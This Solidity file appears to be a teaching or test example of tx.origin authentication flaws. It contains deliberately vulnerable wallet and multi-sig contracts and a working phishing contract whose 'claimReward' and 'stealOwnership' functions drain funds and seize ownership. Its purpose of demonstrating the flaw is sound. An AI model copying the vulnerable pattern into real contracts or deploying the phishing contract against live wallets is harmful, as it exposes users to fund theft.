// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

/**
 * @title Vulnerable tx.origin Authentication
 * @notice This contract is INTENTIONALLY VULNERABLE to tx.origin phishing attacks
 * @dev DO NOT USE IN PRODUCTION
 * 
 * Vulnerability: Using tx.origin for authentication allows phishing attacks
 * where a malicious contract tricks the owner into calling it, then uses
 * the owner's tx.origin to call privileged functions.
 */
contract VulnerableWalletTxOrigin {
    address public owner;
    
    event Withdrawal(address indexed to, uint256 amount);
    event OwnershipTransferred(address indexed previousOwner, address indexed newOwner);
    
    constructor() {
        owner = msg.sender;
    }
    
    /// @notice Deposit ETH
    function deposit() external payable {}
    
    /// @notice VULNERABLE: Uses tx.origin for authentication
    function withdraw(address payable to, uint256 amount) external {
        // VULNERABILITY: tx.origin returns the original sender of the transaction
        // If owner calls a malicious contract, that contract can call this function
        // and tx.origin will still be the owner
        require(tx.origin == owner, "Not owner");
        
        (bool success, ) = to.call{value: amount}("");
        require(success, "Transfer failed");
        
        emit Withdrawal(to, amount);
    }
    
    /// @notice VULNERABLE: Transfer ownership using tx.origin
    function transferOwnership(address newOwner) external {
        // VULNERABILITY: Same issue - can be exploited via phishing
        require(tx.origin == owner, "Not owner");
        
        address previousOwner = owner;
        owner = newOwner;
        
        emit OwnershipTransferred(previousOwner, newOwner);
    }
    
    /// @notice Get balance
    function getBalance() external view returns (uint256) {
        return address(this).balance;
    }
}

/**
 * @title Phishing Contract
 * @notice Malicious contract that exploits tx.origin vulnerability
 */
contract TxOriginPhishing {
    VulnerableWalletTxOrigin public vulnerableWallet;
    address public attacker;
    
    constructor(address _vulnerableWallet) {
        vulnerableWallet = VulnerableWalletTxOrigin(_vulnerableWallet);
        attacker = msg.sender;
    }
    
    /// @notice Innocent-looking function that owner might call
    /// @dev This could be disguised as a token claim, airdrop, etc.
    function claimReward() external {
        // When the owner calls this function, tx.origin is the owner
        // This contract then calls withdraw on the vulnerable wallet
        // and tx.origin is still the owner, so the check passes!
        
        uint256 balance = vulnerableWallet.getBalance();
        vulnerableWallet.withdraw(payable(attacker), balance);
    }
    
    /// @notice Alternative attack: transfer ownership
    function stealOwnership() external {
        vulnerableWallet.transferOwnership(attacker);
    }
    
    receive() external payable {}
}

/**
 * @title Another tx.origin Vulnerability Example
 * @notice Vulnerable multi-sig wallet using tx.origin
 */
contract VulnerableMultiSig {
    address public owner1;
    address public owner2;
    uint256 public requiredConfirmations = 2;
    
    mapping(uint256 => bool) public owner1Confirmed;
    mapping(uint256 => bool) public owner2Confirmed;
    uint256 public transactionCount;
    
    event TransactionExecuted(uint256 indexed txId, address indexed to, uint256 amount);
    
    constructor(address _owner1, address _owner2) {
        owner1 = _owner1;
        owner2 = _owner2;
    }
    
    /// @notice Deposit ETH
    function deposit() external payable {}
    
    /// @notice VULNERABLE: Confirm transaction using tx.origin
    function confirmTransaction(uint256 txId) external {
        // VULNERABILITY: Using tx.origin for owner check
        if (tx.origin == owner1) {
            owner1Confirmed[txId] = true;
        } else if (tx.origin == owner2) {
            owner2Confirmed[txId] = true;
        } else {
            revert("Not an owner");
        }
    }
    
    /// @notice VULNERABLE: Execute transaction using tx.origin
    function executeTransaction(uint256 txId, address payable to, uint256 amount) external {
        require(owner1Confirmed[txId] && owner2Confirmed[txId], "Not enough confirmations");
        
        // VULNERABILITY: tx.origin check can be bypassed
        require(tx.origin == owner1 || tx.origin == owner2, "Not owner");
        
        (bool success, ) = to.call{value: amount}("");
        require(success, "Transfer failed");
        
        emit TransactionExecuted(txId, to, amount);
    }
    
    function getBalance() external view returns (uint256) {
        return address(this).balance;
    }
}